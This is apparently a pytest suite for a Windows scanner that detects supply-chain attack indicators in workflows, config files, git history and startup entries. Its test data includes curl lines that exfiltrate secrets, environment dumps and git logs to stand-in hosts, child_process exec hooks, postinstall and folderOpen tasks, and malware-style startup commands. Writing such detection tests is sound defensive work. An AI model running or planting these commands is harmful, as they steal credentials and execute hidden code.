"""Tests that a scan neither misses published attack signs nor hides what it could not check."""

from __future__ import annotations

import json
import os
import stat
import struct
import subprocess
import sys
import time
from pathlib import Path
from types import SimpleNamespace
from typing import Any

import psutil
import pytest

from pywinguard.core import system
from pywinguard.core.backup import RegistryBackupManager
from pywinguard.core.quarantine import QuarantineManager
from pywinguard.debloat.telemetry import TelemetryManager
from pywinguard.optimizer.cleaner import CleanupManager
from pywinguard.scanner import git_safety
from pywinguard.scanner.local_scanner import LocalScanner, LocalScanResult
from pywinguard.scanner.rule_engine import RuleEngine
from pywinguard.scanner.shell_link import shortcut_command

windows_only = pytest.mark.skipif(sys.platform != "win32", reason="Windows-specific behaviour")

SECRET = "${{ secrets.TOKEN }}"
OBFUSCATED = "var _0x1a2b3c = 1;"


def _git(repo: Path, *args: str) -> str:
    git = system.find_git()
    if git is None:
        pytest.skip("git is not installed")
    identity = ("-c", "user.name=t", "-c", "user.email=t@example.com", "-c", "commit.gpgsign=false")
    done = subprocess.run(
        [git, "-C", str(repo), *identity, *args], capture_output=True, text=True, check=True
    )
    return done.stdout.strip()


def _repo(path: Path, *, message: str = "init") -> Path:
    path.mkdir()
    _git(path, "init", "-q", "-b", "main")
    _git(path, "commit", "-q", "--allow-empty", "-m", message)
    return path


def _scan(folder: Path) -> LocalScanResult:
    return LocalScanner().scan_directories([folder])


def _ids(result: LocalScanResult) -> set[str]:
    return {finding.rule_id for finding in result.findings}


# ---------------------------------------------------------------------------------- rules


@pytest.mark.parametrize(
    ("target", "text", "rel_path", "expected"),
    [
        ("git_branch_or_pr", "origin/ci-check-1234", None, "WFX-001"),
        ("git_branch_or_pr", "chore/a1b2c3d4", None, "WFX-007"),
        ("git_commit_message", "ci: refresh build cache", None, "WFX-002"),
        ("workflow_filename", "build-audit-a1b2c3.yml", None, "WFX-008"),
        ("file_path", "docs/wfx-audit.md", None, "WFX-009"),
        ("file_path", "tools/temp_auto_push.bat", None, "PR-009"),
        ("workflow_content", "- name: Pass runtime\n", None, "WFX-005"),
        ("workflow_content", "url: http://194.150.166.244:8080", None, "WFX-005"),
        ("git_commit_message", "Add Github Actions Security workflow", None, "GA-007"),
        ("workflow_content", 'curl --data-binary "$f" "http://x/?c=monami"', None, "GA-006"),
        ("workflow_content", "- name: Prepare Cache Busting", None, "GA-006"),
        (
            "workflow_content",
            f"curl -d 'A={SECRET}&B={SECRET}&C={SECRET}' https://x",
            None,
            "GA-004",
        ),
        ("workflow_content", f"curl -s -X POST -d 'A={SECRET}' https://x", None, "GA-008"),
        ("workflow_content", 'curl -d "$(env | base64)" https://x', None, "GA-004"),
        ("workflow_content", "run: env | base64 | curl -d @- https://x", None, "GA-004"),
        ("workflow_content", "git log --all -p | curl -d @- https://x", None, "GA-004"),
        ("workflow_content", "curl \\\n  -X POST \\\n  http://203.0.113.9/c", None, "GA-004"),
        ("file_content", OBFUSCATED, "eslint.config.mjs", "PR-001"),
        ("file_content", OBFUSCATED, "web/tailwind.config.ts", "PR-001"),
        ("file_content", OBFUSCATED, "vite.config.js", "PR-001"),
        ("file_content", "export default {}" + " " * 200 + "run()", "next.config.js", "PR-001"),
        ("file_content", "global['!'] = '8-1'", "postcss.config.mjs", "PR-001"),
        ("file_content", "require('child_process').exec('start x')", "vue.config.js", "PR-008"),
        (
            "file_content",
            "require('child_process').execSync('git log; curl x')",
            "vite.config.js",
            "PR-008",
        ),
        ("file_content", '{"postinstall": "sh setup.sh"}', "package.json", "WFX-010"),
        (
            "file_content",
            '{"command": "node a.ttf", "runOn": "folderOpen"}',
            ".vscode/tasks.json",
            "PR-002",
        ),
    ],
)
def test_published_attack_signs_are_detected(
    target: str, text: str, rel_path: str | None, expected: str
) -> None:
    """Every indicator taken from a public report is matched by its rule."""
    findings = RuleEngine().evaluate_text(target, text, location="x", rel_path=rel_path)
    assert expected in {finding.rule_id for finding in findings}


@pytest.mark.parametrize(
    ("target", "text", "rel_path"),
    [
        ("git_branch_or_pr", "chore/refactor", None),
        ("git_branch_or_pr", "chore/issue123", None),
        ("git_branch_or_pr", "chore/node2024", None),
        ("git_branch_or_pr", "ci-check-runner", None),
        ("workflow_filename", "build-audit.yml", None),
        ("git_commit_message", "Add GitHub Actions security workflow", None),
        ("workflow_content", 'curl --data \'{"text":"x"}\' ${{ secrets.SLACK_WEBHOOK_URL }}', None),
        ("workflow_content", 'curl -d \'{"environment":"prod"}\' https://api.example.com', None),
        ("workflow_content", "curl http://192.168.1.10/deploy http://10.0.0.5/", None),
        ("workflow_content", "docker run --env A=1 app | curl -d @- https://x", None),
        (
            "file_content",
            "require('child_process').execSync('git rev-parse HEAD')",
            "next.config.js",
        ),
        ("file_content", "module.exports = {}\n" + " " * 300 + "\n", "jest.config.js"),
        ("file_content", '{"postinstall": "patch-package && ./scripts/fix.sh"}', "package.json"),
        (
            "file_content",
            '{"command": "npm run watch", "runOn": "folderOpen"}',
            ".vscode/tasks.json",
        ),
    ],
)
def test_ordinary_projects_are_not_flagged(target: str, text: str, rel_path: str | None) -> None:
    """Common honest workflows, branches, and scripts raise no alert."""
    assert RuleEngine().evaluate_text(target, text, location="x", rel_path=rel_path) == []


def test_text_rules_stay_fast_on_hostile_input() -> None:
    """A crafted file must not be able to stall the scan."""
    engine = RuleEngine()
    samples = (
        "curl " * 60_000,
        "curl -d '" + "${{ secrets.A " * 20_000,
        ("x" + " " * 149) * 2_000,
        " " * 300_000,
        "env " * 60_000,
        "git log -p " * 25_000,
        '"install": "' + "a " * 100_000,
        "require('child_process').exec(" * 10_000,
        "curl \\\n" * 40_000,
        "AppData\\Local\\" * 15_000,
        "AppData\\Local\\fa-solid\\postcss" * 7_000,
        "node \\Temp\\" * 20_000,
    )
    paths = {"file_content": ("package.json", "a.config.js", ".vscode/tasks.json", "a.woff2")}
    started = time.perf_counter()
    for target in ("workflow_content", "file_content", "git_commit_message", "windows_persistence"):
        for path in paths.get(target, ("x",)):
            for sample in samples:
                engine.evaluate_text(target, sample, location="x", rel_path=path)
    assert time.perf_counter() - started < 8


def test_font_headers_accept_lfs_stubs_but_not_scripts() -> None:
    """A font that git LFS has not downloaded is not a fake font."""
    stub = (
        f"version https://git-lfs.github.com/spec/v1\noid sha256:{'a' * 64}\nsize 12345\n".encode()
    )

    def _check(content: bytes) -> list[str]:
        findings = RuleEngine().evaluate_bytes(
            "file_content", content, location="x", rel_path="a.woff2"
        )
        return [finding.rule_id for finding in findings]

    assert _check(stub) == []
    assert _check(stub + b"require('fs')") == ["PR-004", "PR-005"]


# --------------------------------------------------------------------------------- folders


def test_unreadable_folder_is_reported(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    """A folder that cannot be opened must keep the scan from being called clean."""
    (tmp_path / "private").mkdir()
    (tmp_path / "z").mkdir()
    (tmp_path / "z" / ".ci-a1b2c3.sh").write_text("x", encoding="utf-8")
    real_scandir = os.scandir

    def _scandir(path: Any) -> Any:
        if Path(path).name == "private":
            raise PermissionError(13, "Access is denied", str(path))
        return real_scandir(path)

    monkeypatch.setattr(os, "scandir", _scandir)
    result = _scan(tmp_path)
    assert len(result.errors) == 1
    assert "private" in result.errors[0]
    assert _ids(result) == {"WFX-003"}


@pytest.mark.parametrize(
    ("selected", "file", "expected"),
    [
        (".github", ".github/workflows/ci.yml", "WFX-005"),
        (".github/workflows", ".github/workflows/ci.yml", "WFX-005"),
        (".vscode", ".vscode/tasks.json", "PR-002"),
    ],
)
def test_selecting_a_config_folder_itself_still_applies_its_rules(
    tmp_path: Path, selected: str, file: str, expected: str
) -> None:
    """Rules match even when the user picks .github or .vscode instead of the project."""
    target = tmp_path / file
    target.parent.mkdir(parents=True)
    target.write_text("bash .ci-a1b2c3.sh curl folderOpen", encoding="utf-8")
    assert expected in _ids(_scan(tmp_path / selected))


# ------------------------------------------------------------------------------------- git


def test_commits_on_other_branches_are_checked(tmp_path: Path) -> None:
    """An attack on a branch that is not checked out is still found."""
    repo = _repo(tmp_path / "repo")
    _git(repo, "checkout", "-q", "-b", "other")
    _git(repo, "commit", "-q", "--allow-empty", "-m", "ci: refresh build cache")
    _git(repo, "checkout", "-q", "main")
    assert "WFX-002" in _ids(_scan(repo))


def test_repository_settings_cannot_hide_history(tmp_path: Path) -> None:
    """Output encoding, column layout, and replace refs must not mask commits or branches."""
    repo = _repo(tmp_path / "repo", message="ci: refresh build cache")
    commit = _git(repo, "rev-parse", "HEAD")
    decoy = _git(repo, "commit-tree", "HEAD^{tree}", "-m", "docs: tidy")
    _git(repo, "replace", commit, decoy)
    _git(repo, "branch", "ci-check-1234")
    _git(repo, "branch", "zebra")
    _git(repo, "config", "i18n.logOutputEncoding", "UTF-16")
    _git(repo, "config", "column.ui", "always")
    result = _scan(repo)
    assert result.errors == []
    assert _ids(result) == {"WFX-001", "WFX-002"}


@pytest.mark.parametrize(
    ("file", "content"),
    [
        ("config", "[include]\n\tpath = //server.invalid/share/config\n"),
        ("config", '[include]\n\tpath = ""//server.invalid/share/config\n'),
        ("config", "[include]\n\tpath = \\\n//server.invalid/share/config\n"),
        ("config", '[core]\n\tattributesFile = "\\\\\\\\server.invalid\\\\share\\\\a"\n'),
        ("config", "[mailmap]\n\tfile = //server.invalid/share/mailmap\n"),
        ("config", "[include]\n\tpath = nested\n"),
        ("config", "[include]\n\tpath = //server.invalid/share/config\n[broken\n"),
        ("commondir", "//server.invalid/share/git\n"),
        ("objects/info/alternates", "//server.invalid/share/objects\n"),
        ("objects/info/alternates", "../borrowed\n"),
        (None, "gitdir: //server.invalid/share/git\n"),
        (None, "gitdir: \\\\server.invalid\\share\\git\n"),
    ],
)
def test_git_never_opens_a_network_location_named_by_a_repository(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, file: str | None, content: str
) -> None:
    """Opening a share would send the user's login hash to a server the repository chose."""
    repo = tmp_path / "repo"
    if file is None:
        repo.mkdir()
        (repo / ".git").write_text(content, encoding="utf-8")
    else:
        git_dir = _repo(repo) / ".git"
        (git_dir / "nested").write_text(
            "[include]\n\tpath = //server.invalid/share/config\n", encoding="utf-8"
        )
        (git_dir / "borrowed" / "info").mkdir(parents=True)
        (git_dir / "borrowed" / "info" / "alternates").write_text(
            "//server.invalid/share/objects\n", encoding="utf-8"
        )
        target = git_dir / file
        target.parent.mkdir(parents=True, exist_ok=True)
        with target.open("a", encoding="utf-8") as handle:
            handle.write(content)

    commands: list[list[str]] = []
    real_run = subprocess.run

    def _run(command: list[str], **kwargs: Any) -> Any:
        commands.append(command)
        return real_run(command, **kwargs)

    monkeypatch.setattr(subprocess, "run", _run)
    result = _scan(repo)
    assert len(result.errors) == 1
    assert "Git history not checked" in result.errors[0]
    # Only the file parser may have run, and never with includes or inside the repository.
    assert all("--no-includes" in command for command in commands)
    assert all(str(repo) not in command[command.index("-C") + 1] for command in commands)


def test_ordinary_git_settings_do_not_stop_the_history_check(tmp_path: Path) -> None:
    """Remotes on a share, local includes, and linked worktrees are all legitimate."""
    repo = _repo(tmp_path / "repo", message="ci: refresh build cache")
    _git(repo, "config", "remote.origin.url", "//server.invalid/share/repo.git")
    _git(repo, "config", "http.proxy", "http://proxy.invalid:8080")
    _git(repo, "config", "include.path", "extra")
    (repo / ".git" / "extra").write_text("[user]\n\tname = x\n", encoding="utf-8")
    _git(repo, "worktree", "add", "-q", str(tmp_path / "linked"))
    for folder in (repo, tmp_path / "linked"):
        result = _scan(folder)
        assert result.errors == []
        assert "WFX-002" in _ids(result)


def test_linked_git_folder_is_not_opened(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    """A .git link can lead anywhere, so it is reported and left alone."""
    monkeypatch.setattr(git_safety, "is_link_like", lambda path: Path(path).name == ".git")
    problem = git_safety.find_unsafe_git_metadata("git", tmp_path, {})
    assert problem is not None
    assert "link" in problem


# ------------------------------------------------------------------------- startup shortcuts


def _shortcut(target: str, arguments: str) -> bytes:
    info_header = struct.pack("<IIIIIII", 0, 0x1C, 1, 0, 0x1C, 0, 0)
    path = target.encode("latin-1") + b"\0"
    link_info = struct.pack("<I", len(info_header) + len(path)) + info_header[4:] + path
    header = struct.pack("<I16xI", 0x4C, 0x02 | 0x20 | 0x80).ljust(0x4C, b"\0")
    return header + link_info + struct.pack("<H", len(arguments)) + arguments.encode("utf-16-le")


def test_startup_shortcut_that_launches_a_hidden_script_is_found(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Startup folders mostly hold shortcuts, so their target and arguments are checked."""
    startup = tmp_path / "Microsoft" / "Windows" / "Start Menu" / "Programs" / "Startup"
    startup.mkdir(parents=True)
    script = r"C:\Users\d\AppData\Roaming\x\a.js"
    (startup / "bad.lnk").write_bytes(_shortcut(r"C:\Windows\System32\wscript.exe", script))
    (startup / "ok.lnk").write_bytes(_shortcut(r"C:\Program Files\App\app.exe", "--tray"))
    monkeypatch.setenv("APPDATA", str(tmp_path))
    monkeypatch.delenv("PROGRAMDATA", raising=False)
    findings: list[Any] = []
    errors: list[str] = []
    LocalScanner()._scan_startup_folders(findings, errors)
    assert errors == []
    assert [(item.rule_id, Path(item.location).name) for item in findings] == [
        ("PR-010", "bad.lnk")
    ]


_TEMP = r"C:\Users\d\AppData\Local\Temp"


@pytest.mark.parametrize(
    ("command", "expected"),
    [
        (rf"node.exe {_TEMP}\fa-solid-400.woff2.js", {"PR-006", "PR-010"}),
        (r"wscript.exe C:\Users\d\AppData\Roaming\x\postcss-worker.js", {"PR-006", "PR-010"}),
        (rf'cmd /c cd "{_TEMP}" && node tasksjacker.cjs', {"PR-006"}),
        (rf"{_TEMP}\polin\run.exe", {"PR-006"}),
        (rf"node.exe {_TEMP}\work\check.mjs", {"PR-010"}),
        (rf'bash.exe -c "cd {_TEMP}; python a.py rules/polinrider.json"', set()),
        (rf"git.exe -C {_TEMP}\postcss-demo show HEAD:package.json", set()),
        (r"node.exe C:\Users\d\AppData\Roaming\npm\node_modules\postcss-cli\index.js", set()),
        (
            r"node.exe C:\Users\d\AppData\Local\npm-cache\_npx\1a\node_modules\postcss\postcss.js",
            set(),
        ),
        (r"C:\Users\d\AppData\Local\Programs\App\app.exe --tray", set()),
    ],
)
def test_startup_commands_separate_known_names_from_ordinary_tools(
    command: str, expected: set[str]
) -> None:
    """Published file names are critical; ordinary developer commands are not."""
    findings = RuleEngine().evaluate_text("windows_persistence", command, location="x")
    assert {finding.rule_id for finding in findings} == expected


def test_running_developer_script_is_rated_below_a_startup_entry(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Tools run scripts from Temp all the time; a known malware name stays critical."""

    def _process(pid: int, script: str) -> SimpleNamespace:
        return SimpleNamespace(
            info={"pid": pid, "name": "node.exe", "exe": "", "cmdline": ["node.exe", script]}
        )

    running = [_process(1, rf"{_TEMP}\work\check.mjs"), _process(2, rf"{_TEMP}\fa-solid-400.js")]
    monkeypatch.setattr(psutil, "process_iter", lambda *_a, **_k: running)
    monkeypatch.setattr(psutil, "win_service_iter", lambda: [], raising=False)
    findings: list[Any] = []
    errors: list[str] = []
    LocalScanner()._scan_processes_and_services(findings, errors)
    assert errors == []
    assert [(item.rule_id, item.severity, item.location[-6:]) for item in findings] == [
        ("PR-010", "medium", "PID 1)"),
        ("PR-006", "critical", "PID 2)"),
        ("PR-010", "medium", "PID 2)"),
    ]


def test_malformed_shortcuts_are_ignored() -> None:
    """Truncated or random data must not raise."""
    whole = _shortcut(r"C:\a.exe", "-x")
    assert shortcut_command(whole) == r'"C:\a.exe" -x'
    for length in range(len(whole)):
        shortcut_command(whole[:length])
    assert shortcut_command(b"\xff" * 200) == ""


# ------------------------------------------------------------------ read-only files and undo


@windows_only
def test_read_only_files_can_be_quarantined_deleted_and_cleaned(tmp_path: Path) -> None:
    """Windows refuses to delete read-only files, which used to look like a locked file."""
    vault = QuarantineManager(tmp_path / "vault")
    for action in ("delete", "empty", "restore"):
        source = tmp_path / f"{action}.js"
        source.write_text("x", encoding="utf-8")
        source.chmod(stat.S_IREAD)
        entry = vault.quarantine_file(source, rule_id="PR-001")
        if action == "delete":
            vault.delete_permanently(entry.quarantine_id)
        elif action == "empty":
            assert vault.empty_quarantine().failed == {}
        else:
            assert vault.restore_file(entry.quarantine_id).read_text(encoding="utf-8") == "x"
        assert list(vault.quarantine_dir.glob("*.qbin")) == []

    cache = tmp_path / "cache"
    cache.mkdir()
    (cache / "pack.idx").write_text("x", encoding="utf-8")
    (cache / "pack.idx").chmod(stat.S_IREAD)
    cleaner = CleanupManager(target_paths_override={"npm_cache": [cache]})
    outcome = cleaner.run_cleanup(["npm_cache"])
    assert (outcome.deleted_files, outcome.skipped_locked) == (1, 0)


@windows_only
def test_read_only_hard_link_is_left_alone(tmp_path: Path) -> None:
    """Links share attributes, so clearing read-only would alter the other copy."""
    original = tmp_path / "original"
    original.write_text("x", encoding="utf-8")
    os.link(original, tmp_path / "linked")
    original.chmod(stat.S_IREAD)
    with pytest.raises(PermissionError):
        system.remove_file(tmp_path / "linked")
    assert not original.stat().st_mode & stat.S_IWRITE


@windows_only
def test_read_only_file_moves_between_drives(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Moving to another drive copies first, and must not leave two files or none."""
    source = tmp_path / "a.js"
    source.write_text("x", encoding="utf-8")
    source.chmod(stat.S_IREAD)

    def _rename(*_args: Any) -> None:
        raise OSError(18, "Cross-device link")

    monkeypatch.setattr(os, "rename", _rename)
    vault = QuarantineManager(tmp_path / "vault")
    entry = vault.quarantine_file(source, rule_id="PR-001")
    assert not source.exists()
    assert (vault.quarantine_dir / entry.quarantined_filename).read_text(encoding="utf-8") == "x"


def test_edited_backup_cannot_write_other_registry_values(tmp_path: Path) -> None:
    """Any program can edit a backup, so a revert as Administrator must not trust its paths."""

    class _Registry:
        HKEY_CURRENT_USER = 1
        HKEY_LOCAL_MACHINE = 2

        def __getattr__(self, name: str) -> Any:
            raise AssertionError(f"registry was touched: {name}")

    entry = {
        "hive": "HKLM",
        "path": r"SOFTWARE\Microsoft\Windows\CurrentVersion\Run",
        "name": "evil",
        "type": "REG_SZ",
        "value": "evil.exe",
        "existed": True,
        "tweak_id": "disable-advertising-id",
    }
    backup = tmp_path / "reg_backup_1.json"
    backup.write_text(json.dumps({"entries": [entry]}), encoding="utf-8")
    manager = TelemetryManager(
        backup_manager=RegistryBackupManager(tmp_path), winreg_module=_Registry()
    )
    result = manager.revert_from_backup(backup)
    assert result.reverted_ids == []
    assert "does not belong" in result.failed["disable-advertising-id"]
